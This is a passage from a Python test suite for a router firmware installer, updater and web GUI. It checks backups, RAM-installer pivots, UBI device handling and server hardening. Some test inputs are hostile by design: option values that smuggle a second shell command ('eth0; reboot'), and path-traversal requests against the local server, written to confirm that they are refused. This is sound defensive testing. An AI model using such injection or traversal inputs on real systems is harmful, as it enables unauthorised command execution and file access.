          r.pivots == 0 and r.flash is None and "config backup" in (r.error or ""))

    box = _UpdateBox(bad_copy=True)
    r = _run_update(box, wired)
    check("a config backup damaged in the copy stops before the pivot",
          r.pivots == 0 and "did not survive" in (r.error or ""))

    box = _UpdateBox()
    r = _run_update(box, ["--dry-run"] + wired)
    check("a dry run never contacts the router",
          r.error is None and not box.offered and r.pivots == 0)

    print("\n[updater: the reboot is not mistaken for the RAM installer]")
    box = _UpdateBox(password="secret", lingers=4)
    r = _run_update(box, wired + ["--root-password", "secret"])
    check("a password-protected old system refusing the RAM password is only 'not yet'",
          r.error is None and r.flash is not None, r.error or "")
    check("the flash runs only once tmpfs answers", r.rootfs_at_flash == "tmpfs")
    check("the kept config reaches sysupgrade",
          r.flash and (r.flash["cfg"] or "").endswith("config-backup.tar.gz"))
    check("the RAM polls offered nothing but the empty password",
          [""] in box.offered and box.offered[-1] == [""])
    check("the manifest allows install.py --verify-only to continue",
          r.manifest and r.manifest["phase"] == "pivot-complete"
          and r.manifest["root_password_set"] is True)
    check("a wired flash may accept the router as its cable's gateway",
          r.flash and r.flash["router_iface"] == "eth0")

    box = _UpdateBox(lingers=4)
    r = _run_update(box, wired)
    check("an old system with no password does not pass for the RAM installer",
          r.error is None and r.rootfs_at_flash == "tmpfs", r.error or "")

    box = _UpdateBox(lands_in="overlay")
    r = _run_update(box, wired, deadline=0.05)
    check("a box that came back on NAND is never flashed",
          r.flash is None and "not seen" in (r.error or ""))
    check("that failure says how to continue", "--config-backup" in (r.error or ""))

    box = _UpdateBox()
    r = _run_update(box, wired, pivot_error=install.Abort("nothing appeared on eth0"),
                    pivot_stage="rebooted")
    check("losing the box after the pivot says how to continue",
          "nothing appeared" in (r.error or "") and "--config-backup" in r.error
          and "replaced" in r.error)

    box = _UpdateBox()
    r = _run_update(box, wired, pivot_error=restore.RestoreError(
        "pivot write did not finish ('fail:1'):\nubiformat: error!"),
        pivot_stage="write-unconfirmed")
    check("a failed pivot write is not dropped as a bare error",
          "ubiformat" in (r.error or "") and "--config-backup" in (r.error or ""),
          r.error or "")
    check("a failed pivot write warns against rebooting",
          "do NOT reboot" in (r.error or ""), r.error or "")

    box = _UpdateBox()
    r = _run_update(box, wired, pivot_error=subprocess.TimeoutExpired("ssh", 30),
                    pivot_stage="write-unconfirmed")
    check("a transport timeout mid-write still gets the retry advice",
          "--config-backup" in (r.error or "") and "do NOT reboot" in (r.error or ""),
          r.error or "")

    box = _UpdateBox()
    r = _run_update(box, wired, pivot_error=restore.RestoreError(
        "img.ubi is 4096 B, ubi_kernel holds 1024 B -- refusing to erase the "
        "installed kernel for an image that cannot fit it"),
        pivot_stage="not-written")
    check("a refusal before the write makes no claim about the kernel",
          "cannot fit" in (r.error or "")
          and "do NOT reboot" not in (r.error or "")
          and "replaced" not in (r.error or ""), r.error or "")
    import updater as _updater
    hint = _updater.retry_hint("/tmp/my runs/config-backup.tar.gz")
    check("the retry hint quotes a path the shell would split",
          "'/tmp/my runs/config-backup.tar.gz'" in hint, hint)

    print("\n[updater: continuing from the RAM installer]")
    box = _UpdateBox(rootfs="tmpfs")
    r = _run_update(box, wired)
    check("the RAM system's defaults are never taken for the owner's config",
          r.flash is None and r.pivots == 0 and "--config-backup" in (r.error or "")
          and not any("sysupgrade -b" in c for c in box.commands))

    box = _UpdateBox(rootfs="tmpfs")
    r = _run_update(box, wired + ["--config-backup", "GOOD_BACKUP"])
    check("a saved backup continues without a second pivot",
          r.error is None and r.pivots == 0 and r.flash
          and r.flash["cfg"] == r.good_backup, r.error or "")

    box = _UpdateBox(rootfs="tmpfs")
    r = _run_update(box, wired + ["--no-keep-settings"])
    check("a clean install continues without a backup",
          r.error is None and r.pivots == 0 and r.flash and r.flash["cfg"] is None,
          r.error or "")

    print("\n[updater: the RAM installer matches the link]")
    box = _UpdateBox()
    r = _run_update(box, [], route="wlan0", transports={"wlan0": "wifi"})
    check("a Wi-Fi laptop gets the installer with radios, unasked",
          r.wifi == [True] and r.flash and r.flash["transport"] == "wifi", r.error or "")
    check("the SSID to rejoin is learned before the write",
          r.flash and r.flash["ssid"] == "Home")
    check("no cable means no gateway exception",
          r.flash and r.flash["router_iface"] is None)

    box = _UpdateBox()
    r = _run_update(box, [], route=None)
    check("no route and no --interface stops before contacting anything",
          r.pivots == 0 and not box.offered and "--interface" in (r.error or ""))

    box = _UpdateBox()
    r = _run_update(box, ["--no-keep-settings"], route="wlan0",
                    transports={"wlan0": "wifi"})
    check("a clean install cannot be verified over the Wi-Fi it turns off",
          _wrote_nothing(box, r) and "clean install" in (r.error or ""))

    print("\n[updater: restoring a key-only config]")
    box = _UpdateBox(rootfs="tmpfs")
    r = _run_update(box, wired + ["--config-backup", "KEY_ONLY_BACKUP"])
    check("a backup that disables password login warns before the write",
          r.flash is not None and "turns off password login" in r.output, r.error or "")
    box = _UpdateBox(rootfs="tmpfs")
    r = _run_update(box, wired + ["--config-backup", "GOOD_BACKUP"])
    check("an ordinary backup does not",
          r.flash is not None and "turns off password login" not in r.output)

    box = _UpdateBox(ssid="")
    r = _run_update(box, [], route="wlan0", transports={"wlan0": "wifi"})
    check("an unknown SSID stops before the kernel is overwritten",
          _wrote_nothing(box, r) and "--wifi-ssid" in (r.error or ""))

    box = _UpdateBox()
    r = _run_update(box, ["--verify-interface", "eth1"], route="wlan0",
                    transports={"wlan0": "wifi", "eth1": "wired"})
    check("Wi-Fi out, cable back: a clean-config check on the cable is allowed",
          r.flash and r.flash["verify"] == "eth1" and r.flash["ssid"] is None,
          r.error or "")


# ---- gui/ -------------------------------------------------------------------


def _gui_modules():
    gui = os.path.join(os.path.dirname(os.path.abspath(__file__)), "gui")
    if gui not in sys.path:
        sys.path.insert(0, gui)
    import app as gui_app
    import prereqs as gui_prereqs
    import runner as gui_runner
    return gui, gui_app, gui_prereqs, gui_runner


def test_gui_runner():
    print("\n[gui: runner]")
    _gui, _app, _prereqs, runner = _gui_modules()

    argv = runner.build_argv("update", {"release": "latest", "wifi_ssid": "Home",
                                        "root_password": "pw", "dry_run": False})
    check("an update keeps the password out of argv and carries no Wi-Fi settings",
          "--root-password" not in argv and not any("wifi" in a for a in argv),
          str(argv))
    check("the tools run under this interpreter", argv[0] == sys.executable)
    check("a real run answers the confirmations up front", "--yes" in argv)
    check("a dry run does not",
          "--yes" not in runner.build_argv("install", {"dry_run": True}))

    for mode, opts, why in (
            ("revert", {"interface": "eth0"}, "image"),
            ("revert", {"stock_image": __file__}, "interface"),
            ("install", {"interface": "eth0; reboot"}, "interface"),
            ("install", {"release": "v1 && x"}, "tag"),
            ("nonsense", {}, "mode")):
        try:
            runner.build_argv(mode, opts)
            check(f"{mode} {sorted(opts)} is refused", False)
        except ValueError as exc:
            check(f"{mode} {sorted(opts)} is refused", why in str(exc), str(exc))

    run = runner.Run("install", {"root_password": "hunter2", "wifi_key": "hunter3",
                                 "wifi_ssid": "Home", "wifi_country": "RU"})
    check("secrets never leave in the shown command",
          "hunter" not in run.shown_argv and "Home" in run.shown_argv, run.shown_argv)
    env = run._child_env()
    check("...but the child receives them in its environment",
          env.get("RD03V2_ROOT_PASSWORD") == "hunter2"
          and env.get("RD03V2_WIFI_KEY") == "hunter3"
          and "hunter2" not in run.argv, str(run.argv))

    print("\n[gui: stages follow the tools' real banners]")
    banners = {
        "=== stage 1: pre-flight (nothing is written) ===": "preflight",
        "=== backup ===": "backup",
        "=== stage 2: pivot (writes the idle slot and the boot flags) ===": "pivot",
        "=== stage 2: pivot into the RAM installer ===": "pivot",
        "=== stage 3: flash (sysupgrade from the RAM system) ===": "flash",
        "=== step 1: pivot into the RAM initramfs ===": "pivot",
        "=== step 2: restore stock ===": "flash",
        "=== step 3: wait for stock ===": "verify",
    }
    root = os.path.dirname(os.path.abspath(__file__))
    source = "".join(open(os.path.join(root, name)).read()
                     for name in ("install.py", "revert.py", "updater.py"))
    for banner, stage in banners.items():
        run = runner.Run("install", {})
        run._interpret(banner)
        check(f"{stage}: {banner[4:-4]}",
              run.stage == stage and banner in source.replace('\\n', ''))

    # Asked directly: under a test runner with no terminal, isatty() is false
    # whether or not stdin was handled.
    run = runner.Run("install", {})
    with mock.patch.object(runner.subprocess, "Popen") as popen, \
            mock.patch.object(runner.threading, "Thread"):
        run.start()
    kwargs = popen.call_args.kwargs
    check("a tool can never wait on a prompt: its stdin is /dev/null",
          kwargs.get("stdin") == subprocess.DEVNULL)
    check("the tools run in English, whatever this system's language",
          kwargs["env"].get("XIAOMI_INSTALL_LANG") == "en")

    run = runner.Run("install", {})
    run._interpret("=== stage 1: pre-flight (nothing is written) ===")
    check("cancel stays possible before anything is written", run.cancellable)
    run._interpret("=== stage 2: pivot into the RAM installer ===")
    check("cancel is refused from the pivot on", not run.cancellable
          and run.cancel() == (False, "unsafe"))

    run = runner.Run("install", {})
    run._interpret("[2] Wi-Fi-only: when the stock network disappears, join 'A' with key 'b'")
    check("the Wi-Fi join banner is recognised",
          any(e["type"] == "wifi" and e["ssid"] == "A" and e["key"] == "b" for e in run.events))
    run = runner.Run("update", {})
    run._interpret("[1] installed release v2.1.2, target v2.1.3: in-place sysupgrade")
    check("an in-place update is announced to the page",
          any(e["type"] == "route" and e.get("route") == "in-place" for e in run.events))
    run = runner.Run("update", {})
    run._interpret("[1] installed release v1.14, target v2.1.3: through the RAM installer")
    check("the RAM route is not mistaken for in-place",
          not any(e["type"] == "route" for e in run.events))
    run = runner.Run("install", {})
    run._interpret("[*] output -> /home/me/my runs/install-1/")
    check("an output path with spaces survives",
          any(e.get("path") == "/home/me/my runs/install-1/" for e in run.events))


def test_gui_strings():
    print("\n[gui: every string exists in every language]")
    gui, _app, prereqs, runner = _gui_modules()
    with open(os.path.join(gui, "static", "strings.json"), encoding="utf-8") as fh:
        strings = json.load(fh)
    with open(os.path.join(gui, "static", "app.js"), encoding="utf-8") as fh:
        script = fh.read()
    with open(os.path.join(gui, "static", "index.html"), encoding="utf-8") as fh:
        page = fh.read()

    import re
    placeholders = lambda text: set(re.findall(r"\{(\w+)\}", text))

    check("the wizard ships every language the command line accepts",
          set(strings) == set(i18n.LANGUAGES) - {"auto"},
          f"{sorted(strings)} vs {sorted(i18n.LANGUAGES)}")
    switch = re.search(r"const LANGS = \[([^\]]+)\]", script)
    check("the language switch offers exactly the catalogues",
          switch is not None and set(re.findall(r'"([^"]+)"', switch.group(1))) == set(strings),
          switch.group(1) if switch else "LANGS not found")

    for language in strings:
        check(f"{language} defines the same keys as English",
              set(strings[language]) == set(strings["en"]),
              str(set(strings["en"]) ^ set(strings[language])))
    different = [(language, k) for language in strings for k in strings[language]
                 if placeholders(strings[language][k]) != placeholders(strings["en"].get(k, ""))]
    check("placeholders match across languages", not different, str(different[:5]))
    untranslated = [(language, k) for language in strings for k in strings[language]
                    if not strings[language][k].strip()]
    check("nothing is left blank", not untranslated, str(untranslated[:5]))

    used = set(re.findall(r'data-i18n(?:-placeholder)?="([^"]+)"', page))
    # Any dotted literal in the script: keys also travel through variables.
    used |= set(re.findall(r'"([a-z_0-9]+(?:\.[a-z_0-9]+)+)"', script)) - {"strings.json"}
    used |= {f"stage.{s}" for s in runner.STAGES}
    used |= {f"prereq.{c['id']}" for c in prereqs.collect()["checks"]}
    # collect() lists only this host's checks: the Windows ones exist only
    # there, and macOS drops nmcli (gui/prereqs.py).
    used |= {"prereq.paramiko", "prereq.passlib", "prereq.powershell", "prereq.nmcli"}
    used |= {f"prereq.platform.{p}" for p in ("linux", "wsl", "windows", "macos", "other")}
    for mode in ("install", "update", "revert"):
        used |= {f"config.lede.{mode}", f"review.action.{mode}", f"mode.{mode}.h"}
    used |= {"cancel.unsafe", "cancel.not_running"}     # `cancel.${code}` from the server
    missing = sorted(key for key in used if key not in strings["en"])
    check("every key the page uses exists", not missing, str(missing))
    unused = sorted(set(strings["en"]) - used)
    check("no key is left unused", not unused, str(unused))

    check("nothing is ever assigned as HTML", not re.search(
        r"\.(?:inner|outer)HTML\s*\+?=|insertAdjacentHTML|document\.write", script))
    check("the page has no inline script or style for the CSP to refuse",
          "<script>" not in page and "style=" not in page and "onclick=" not in page)
    check("secrets are password fields",
          all(f'id="{name}" type="password"' in page
              for name in ("wifi-key", "root-password", "current-password")))
    check("the false A/B claim on the revert card is gone",
          all("A/B" not in strings[language]["mode.revert.tag"] for language in strings))
    check("the typed confirmation differs from a stray keystroke in every language",
          all(len(strings[language]["confirm.word"]) > 3 for language in strings))


def test_gui_server():
    print("\n[gui: server]")
    import http.client
    _gui, app, _prereqs, runner = _gui_modules()
    server = app.Server(("127.0.0.1", 0), app.Handler)
    port = server.server_address[1]
    threading.Thread(target=server.serve_forever, daemon=True).start()

    def call(method, path, body=None, headers=None):
        conn = http.client.HTTPConnection("127.0.0.1", port, timeout=20)
        conn.putrequest(method, path, skip_accept_encoding=True)
        for name, value in (headers or {}).items():
            conn.putheader(name, value)
        data = json.dumps(body).encode() if body is not None else b""
        conn.putheader("Content-Length", str(len(data)))
        conn.endheaders(data)
        response = conn.getresponse()
        payload = response.read()
        conn.close()
        return response, payload

    def api(path):
        return f"{path}{'&' if '?' in path else '?'}t={app.TOKEN}"

    def wait_all_finished():
        deadline = time.time() + 15
        while time.time() < deadline:
            if all(r.finished for r in runner._RUNS.values()):
                return
            time.sleep(0.05)

    try:
        response, body = call("GET", "/?t=x")
        check("the page is served without a token", response.status == 200 and b"<html" in body)
        check("the page carries a CSP and no referrer",
              "default-src 'self'" in (response.getheader("Content-Security-Policy") or "")
              and response.getheader("Referrer-Policy") == "no-referrer")
        response, _ = call("GET", "/strings.json")
        check("translations are served as JSON", response.status == 200
              and "json" in response.getheader("Content-Type"))
        # Files that really exist out there, or the 404 would prove nothing.
        for path in ("/../app.py", "/%2e%2e/app.py", "/..%2fapp.py", "/..%5capp.py",
                     "/static/../../app.py", "/../../updater.py"):
            response, body = call("GET", path)
            check(f"no escape from the static directory: {path}",
                  response.status == 404 and b"import" not in body)

        response, _ = call("GET", "/api/prereqs")
        check("the API refuses a missing token", response.status == 403)
        response, _ = call("GET", "/api/prereqs?t=%D0%B9")
        check("a non-ASCII token is a refusal, not a crash", response.status == 403)
        response, body = call("GET", api("/api/prereqs"))
        check("the API answers with the token", response.status == 200
              and "platform" in json.loads(body))
        response, _ = call("POST", api("/api/run"), {"mode": "nonsense"})
        check("a bad request is a 400", response.status == 400)

        script = ("import sys, time\n"
                  "print('stdin is a tty:', sys.stdin.isatty(), flush=True)\n"
                  "print('=== stage 1: pre-flight ===', flush=True)\n"
                  "time.sleep(0.6)\n")
        with mock.patch.object(runner, "build_argv",
                               return_value=[sys.executable, "-c", script]):
            response, body = call("POST", api("/api/run"), {"mode": "install", "options": {}})
            run_id = json.loads(body).get("run_id")
            check("a run starts", response.status == 200 and bool(run_id))
            response, body = call("POST", api("/api/run"), {"mode": "install", "options": {}})
            check("a second run while one is active is refused",
                  response.status == 409 and json.loads(body).get("code") == "busy")
            wait_all_finished()
            response, body = call("GET", api(f"/api/stream/{run_id}"))
            events = [json.loads(line[6:]) for line in body.decode().splitlines()
                      if line.startswith("data: ")]
            ids = [line[4:] for line in body.decode().splitlines() if line.startswith("id: ")]
            logs = [e["line"] for e in events if e["type"] == "log"]
            check("a tool's output reaches the stream",
                  "stdin is a tty: False" in logs, str(logs))
            check("the stream ends with the outcome",
                  events and events[-1]["type"] == "done" and events[-1]["ok"] is True)
            check("the stage tracker is fed",
                  any(e["type"] == "stage" and e["stage"] == "preflight" for e in events))
            response, body = call("GET", api(f"/api/stream/{run_id}"),
                                  headers={"Last-Event-ID": ids[-2]})
            again = [json.loads(line[6:]) for line in body.decode().splitlines()
                     if line.startswith("data: ")]
            check("a reconnecting browser does not replay the log",
                  len(again) == 1 and again[0]["type"] == "done", str(len(again)))
            response, _ = call("POST", api("/api/run"), {"mode": "install", "options": {}})
            check("the next run may start once it finished", response.status == 200)
            wait_all_finished()
    finally:
        server.shutdown()
        server.server_close()
        wait_all_finished()
        runner._RUNS.clear()


def test_default_routes_fail_closed():
    """An unreadable route table must not read as "not your gateway"."""
    print("\n[host: default routes]")
    with mock.patch.object(install.subprocess, "run", side_effect=OSError("no ip")):
        try:
            install.default_routes()
            error = "no error"
        except install.Abort as exc:
            error = str(exc)
    check("an unreadable route table fails closed", "default routes" in error, error)

    failed = mock.Mock(returncode=2, stdout="", stderr="ip: bad")
    with mock.patch.object(install.subprocess, "run", return_value=failed):
        try:
            install.default_routes()
            error = "no error"
        except install.Abort as exc:
            error = str(exc)
    check("a failing ip command fails closed", "default routes" in error, error)

    empty = mock.Mock(returncode=0, stdout="", stderr="")
    with mock.patch.object(install.subprocess, "run", return_value=empty):
        check("a genuinely empty table is still no gateways",
              install.default_routes() == [], "")


def test_update_verification():
    """The update must verify the right network, and the right build."""
    print("\n[updater: what it verifies against]")
    import types
    import devices as _devices
    import updater
    profile = _devices.get_profile("rd03v2")

    with tempfile.TemporaryDirectory() as tmp:
        wifi = os.path.join(tmp, "wifi.tar.gz")
        install.build_config_tar(wifi, "Home Net's", "hunter22", profile)
        plain = os.path.join(tmp, "plain.tar.gz")
        install.build_config_tar(plain, None, None, profile)

        check("the archive's SSID is read back, quotes and all",
              install.ssid_from_config_archive(wifi, profile) == "Home Net's",
              install.ssid_from_config_archive(wifi, profile))
        check("an archive without Wi-Fi yields no SSID",
              install.ssid_from_config_archive(plain, profile) == "",
              install.ssid_from_config_archive(plain, profile))

        args = types.SimpleNamespace(wifi_ssid=None, keep_settings=True,
                                     config_backup=wifi)
        check("on the resume path the SSID comes from the archive",
              updater.permanent_ssid("ram-host", args, "wifi", "tmpfs",
                                     profile) == "Home Net's")

        args = types.SimpleNamespace(wifi_ssid=None, keep_settings=True,
                                     config_backup=None)
        try:
            updater.permanent_ssid("ram-host", args, "wifi", "tmpfs", profile)
            error = "no error"
        except install.Abort as exc:
            error = str(exc)
        check("the RAM installer's own SSID is never used as the owner's",
              "RAM installer" in error, error)

    with mock.patch.object(install, "ssh", return_value=(0, "r0+38070\n")):
        check("a matching installed revision passes",
              install.require_expected_revision("h", "r0+38070") == "r0+38070")
        check("an unpublished revision is logged, not failed",
              install.require_expected_revision("h", "") == "r0+38070")
        try:
            install.require_expected_revision("h", "r0+99999")
            error = "no error"
        except install.Abort as exc:
            error = str(exc)
        check("a different build coming up is refused",
              "came up on revision" in error, error)


def test_ubi9_reservation():
    """Every read-back must refuse a device 9 it does not own."""
    print("\n[ubi: device 9 is reserved toolchain-wide]")

    class FakeChannel:
        def __init__(self, map_reply):
            self.map_reply = map_reply
            self.commands = []

        def run(self, cmd, timeout=120, retries=2, quiet=False):
            self.commands.append(cmd)
            if cmd.startswith("for u in /sys/class/ubi"):
                return self.map_reply
            return 0, ""

    ch = FakeChannel((0, "ubi0 0\nubi9 5\n"))
    try:
        install.verify_written(ch, 9, "deadbeef", 4096)
        error = "no error"
    except install.Abort as exc:
        error = str(exc)
    check("the install read-back refuses a device 9 on another mtd",
          "attached to mtd5" in error, error)
    check("the install read-back detaches nothing before that check",
          not [c for c in ch.commands if c.startswith("ubidetach")],
          str(ch.commands))

    with mock.patch.object(restore, "ssh", return_value=(0, "ubi0 0\nubi9 7\n")):
        try:
            restore.require_own_ubi9("router.test", 9)
            error = "no error"
        except restore.RestoreError as exc:
            error = str(exc)
    check("the restore read-back refuses a device 9 on another mtd",
          "attached to mtd7" in error, error)

    for label, reply, wanted in (
            ("unreadable map", (1, "cat: /sys/class/ubi: No such file"),
             "cannot account for"),
            ("partial map", (0, "ubi0 0\nubi9\n"), "cannot account for"),
            ("live target", (0, "ubi0 9\n"), "already has ubi0 attached")):
        ch = FakeChannel(reply)
        try:
            install.verify_written(ch, 9, "deadbeef", 4096)
            error = "no error"
        except install.Abort as exc:
            error = str(exc)
        check(f"the install read-back fails closed on an {label}",
              wanted in error, error)

        with mock.patch.object(restore, "ssh", return_value=reply):
            try:
                restore.require_own_ubi9("router.test", 9)
                error = "no error"
            except restore.RestoreError as exc:
                error = str(exc)
        check(f"the restore read-back fails closed on an {label}",
              wanted in error, error)

    # do_restore runs from the RAM initramfs, where a successful, empty map is
    # the normal case: nothing has to be attached there. Treating it as
    # unreadable would abort every stock restore after the write.
    # The shape a real router returns: device dirs plus volume dirs, whose
    # mtd_num is empty. Before this was handled, every map on hardware looked
    # unreadable and the pivot refused a healthy box.
    real = "ubi0 19\nubi0_0 \nubi0_1 \nubi0_127 \n"
    ch = FakeChannel((0, real))
    try:
        install.require_own_ubi9(ch, 18)
        error = "no error"
    except install.Abort as exc:
        error = str(exc)
    check("volume directories in the map do not look like unreadable entries",
          error == "no error", error)

    with mock.patch.object(restore, "ssh", return_value=(0, real)):
        try:
            restore.require_own_ubi9("router.test", 18)
            error = "no error"
        except restore.RestoreError as exc:
            error = str(exc)
    check("the restore map parser ignores volume directories too",
          error == "no error", error)

    with mock.patch.object(restore, "ssh", return_value=(0, "")):
        try:
            restore.require_own_ubi9("router.test", 9)
            error = "no error"
        except restore.RestoreError as exc:
            error = str(exc)
    check("the restore read-back allows a clean empty map",
          error == "no error", error)

    with mock.patch.object(restore, "ssh", return_value=(0, "ubi0 0\n")):
        try:
            restore.require_own_ubi9("router.test", 9)
            error = "no error"
        except restore.RestoreError as exc:
            error = str(exc)
    check("a device 9 that is not attached at all is left alone",
          error == "no error", error)


def test_pivot_advice():
    """A tagged failure must become an instruction, not a bare message."""
    print("\n[revert: advice after a failed pivot]")
    import revert

    class Tagged(Exception):
        pass

    # The CLI reports these instead of tracebacking; everything else raises.
    class Tagged(Exception):
        pass

    reported = Tagged("boom")
    reported.pivot_stage = "not-written"
    for error, expected in (
            (restore.RestoreError("x"), True),
            (install.Abort("x"), True),
            (subprocess.TimeoutExpired("ssh", 30), True),
            (reported, True),
            (OSError("plain"), False)):
        check(f"{type(error).__name__} is {'reported' if expected else 'raised'}",
              revert.is_reported_failure(error) is expected, repr(error))

    for stage, wanted in (("write-unconfirmed", "Do NOT reboot"),
                          ("rebooted", "Reach the RAM installer"),
                          ("not-written", None),
                          (None, None)):
        error = Tagged("boom")
        if stage:
            error.pivot_stage = stage
        advice = revert.pivot_advice(error)
        label = stage or "no tag"
        check(f"{label} gets {'advice' if wanted else 'no advice'}",
              (wanted in advice) if wanted else advice is None, str(advice))


def test_revert_pivot_guards():
    """The revert pivot must refuse what the A/B paths refuse, before erasing."""
    print("\n[revert: the pivot's preconditions]")
    import revert

    def pivot(mtd, ssh_reply=(0, "")):
        with tempfile.NamedTemporaryFile(suffix=".ubi") as image:
            image.write(b"x" * 4096)
            image.flush()
            with mock.patch.object(revert.restore, "mtd_map", return_value=mtd), \
                    mock.patch.object(revert.install, "ssh", return_value=ssh_reply):
                try:
                    revert.pivot_to_ram("router.test", image.name, "unused.itb", None)
                except revert.restore.RestoreError as exc:
                    return exc
        return None

    layout = {"ubi_kernel": {"index": 9, "size": 1024},
              "rootfs": {"index": 10, "size": 8192}}
    error = pivot(layout)
    # ubiformat erases PEBs as it writes, so this has to fail before the write,
    # not after it has already taken the installed kernel with it.
    check("an image too large for ubi_kernel is refused before ubiformat",
          "cannot fit" in str(error), str(error) or "no error")

    roomy = {"ubi_kernel": {"index": 9, "size": 8192},
             "rootfs": {"index": 10, "size": 8192}}
    error = pivot(roomy)
    check("the pivot fails closed when it cannot see the attached UBIs",
          "could not read" in str(error), str(error) or "no error")

    # ubi0 on mtd9 means a real UBI -- the running one -- sits on ubi_kernel.
    error = pivot(roomy, (0, "ubi0 9\n"))
    check("the pivot refuses ubi_kernel when a live UBI sits on it",
          "attached at runtime" in str(error), str(error) or "no error")

    # A dry run must not change kernel state at all: the interlock only reads,
    # and the detach happens after this gate.
    def dry(attached, state="status=done pid=1 active=0 lock=0"):
        commands = []

        def ssh(host, command, **kwargs):
            commands.append(command)
            if command.startswith("s=$(cat /tmp/pv.status"):
                return 0, state
            return 0, attached

        with tempfile.NamedTemporaryFile(suffix=".ubi") as image:
            image.write(b"x" * 4096)
            image.flush()
            with mock.patch.object(revert.restore, "mtd_map", return_value=roomy), \
                    mock.patch.object(revert.install, "ssh", side_effect=ssh), \
                    mock.patch.object(revert.install, "expected_volume",
                                      return_value=(b"x" * 10, "md5")):
                try:
                    result = revert.pivot_to_ram("router.test", image.name,
                                                 "unused.itb", None, dry_run=True)
                except revert.restore.RestoreError as exc:
                    return exc, commands
        return result, commands

    result, commands = dry("ubi0 10\n")
    check("a dry run stops before the write",
          result is None and not [c for c in commands if c.startswith("ubidetach")],
          str(commands))

    result, commands = dry("ubi0 10\nubi9 9\n")
    check("a dry run does not detach even a stale read-back device",
          result is None and not [c for c in commands if c.startswith("ubidetach")],
          str(commands))

    # "It was not busy" proves nothing: a live device 9 with no open reference
    # detaches just as cleanly, so only a prior pivot makes device 9 ours.
    result, commands = dry("ubi0 10\nubi9 9\n", state="status= pid= active=0 lock=0")
    check("device 9 on ubi_kernel is refused when no pivot ran here",
          isinstance(result, revert.restore.RestoreError)
          and "no record of a pivot" in str(result)
          and "ubidetach -d 9" in str(result), str(result))

    result, commands = dry("nonsense line\n")
    check("the pivot fails closed on an unreadable attached-UBI map",
          isinstance(result, revert.restore.RestoreError)
          and "refusing to pick a target" in str(result), str(result))

    result, commands = dry("ubi0 10\nubi9 5\n")
    check("a device 9 attached to another mtd is never detached",
          isinstance(result, revert.restore.RestoreError)
          and "attached to mtd5" in str(result), str(result))

    # Every one of those refusals happened before anything was erased, and
    # updater picks its advice from this tag: a wrong tag would tell the
    # operator that nothing bootable is left when the box is perfectly intact.
    check("a refusal before the write is tagged not-written",
          all(getattr(e, "pivot_stage", None) == "not-written"
              for e in (pivot(layout), pivot(roomy), pivot(roomy, (0, "ubi0 9\n")))),
          "missing or wrong pivot_stage")


def test_kernel_volume_id():
    """The read-back must find the kernel volume by name, not by position."""
    print("\n[revert: reading the kernel volume back]")
    import revert

    multi = ("Volume ID:   0 (on ubi9)\n"
             "Type:          dynamic\n"
             "Name:          rootfs\n"
             "Volume ID:   1 (on ubi9)\n"
             "Type:          dynamic\n"
             "Name:          kernel\n"
             "Volume ID:   2 (on ubi9)\n"
             "Name:          rootfs_data\n")
    check("the kernel volume is found by name, not by position",
          revert.kernel_volume_id(multi) == "1", revert.kernel_volume_id(multi))
    check("a volume named rootfs is not taken for the kernel",
          revert.kernel_volume_id("Volume ID:   0 (on ubi9)\nName: rootfs\n") is None)


def test_read_back_kernel():
    """The read-back attaches, reads the named volume, and always detaches."""
    print("\n[revert: the read-back]")
    import revert
    volumes = ("Volume ID:   0 (on ubi9)\nName:          rootfs\n"
               "Volume ID:   1 (on ubi9)\nName:          kernel\n")

    def fake(md5_line):
        calls = []

        def ssh(host, command, **kwargs):
            calls.append(command)
            if command.startswith("ubiattach"):
                return 0, ""
            if command.startswith("ubinfo"):
                return 0, volumes
            if command.startswith("md5sum /dev/ubi9_"):
                return 0, md5_line + "\n4096"
            return 0, ""
        return ssh, calls

    ssh, calls = fake("abc123  4096")
    with mock.patch.object(revert.install, "ssh", side_effect=ssh):
        dev = revert.read_back_kernel("router.test", 9, "abc123")
    check("the read-back reads the kernel volume, not volume 0",
          dev == "/dev/ubi9_1", dev)
    check("the read-back detaches device 9 again on the way out",
          sum(1 for c in calls if c.startswith("ubidetach")) == 2, str(calls))

    ssh, calls = fake("deadbeef  4096")
    with mock.patch.object(revert.install, "ssh", side_effect=ssh):
        try:
            revert.read_back_kernel("router.test", 9, "abc123")
            error = "no error"
        except revert.restore.RestoreError as exc:
            error = str(exc)
    check("a mismatched read-back refuses loudly without rebooting",
          "Do NOT reboot" in error, error)
    check("a mismatched read-back still detaches device 9",
          sum(1 for c in calls if c.startswith("ubidetach")) == 2, str(calls))


def test_pivot_stage_tagging():
    """The stage tag is what updater turns into advice; test its producer.

    Since updater picks "do not reboot, retry" vs "reach the RAM installer"
    from `pivot_stage`, a wrong tag is a wrong instruction on the one path with
    no fallback.
    """
    print("\n[revert: tagging how far the pivot got]")
    import revert

    roomy = {"ubi_kernel": {"index": 9, "size": 8192},
             "rootfs": {"index": 10, "size": 8192}}

    def scripted(*, job_state="status= pid= active=0 lock=0", job_state_rc=0,
                 poll="fail:1", md5=None, discover=None, launch="rc=0",
                 launch_rc=0, attached="ubi0 10\n", stale_md5=None):
        seen = {"detached": False, "commands": [], "scp": []}

        def ssh(host, command, **kwargs):
            seen["commands"].append(command)
            if command.startswith("for u in /sys/class/ubi/ubi"):
                return 0, attached
            if command.startswith("s=$(cat /tmp/pv.status"):
                return job_state_rc, job_state
            if command.startswith("md5sum /tmp/ini.ubi"):
                return 0, md5 + "  /tmp/ini.ubi"
            if command.startswith("start-stop-daemon -S -b -x /tmp/pv.sh"):
                return launch_rc, launch
            if command.startswith("cat /tmp/pv.status"):
                return 0, poll
            if command.startswith("tail -20 /tmp/pv.log"):
                return 0, "ubiformat: error!"
            if command.startswith("ubinfo"):
                return 0, "Volume ID:   1 (on ubi9)\nName:          kernel\n"
            if command.startswith("md5sum /dev/ubi9_"):
                # Before we drop device 9, report what the stale one holds.
                if stale_md5 and not seen["detached"]:
                    return 0, stale_md5 + "\n4096"
                return 0, md5 + "\n4096"
            if command.strip() == "ubidetach -d 9":
                seen["detached"] = True
                return 0, ""
            return 0, ""
        ssh.seen = seen
        return ssh

    def run(iface=None, **kwargs):
        with tempfile.NamedTemporaryFile(suffix=".ubi") as image:
            image.write(b"x" * 4096)
            image.flush()
            md5 = hashlib.md5(b"x" * 4096).hexdigest()
            ssh = scripted(md5=md5, **kwargs)
            run.seen = ssh.seen
            patches = [
                mock.patch.object(revert.restore, "mtd_map", return_value=roomy),
                mock.patch.object(revert.install, "ssh", side_effect=ssh),
                mock.patch.object(
                    revert.install, "scp_to",
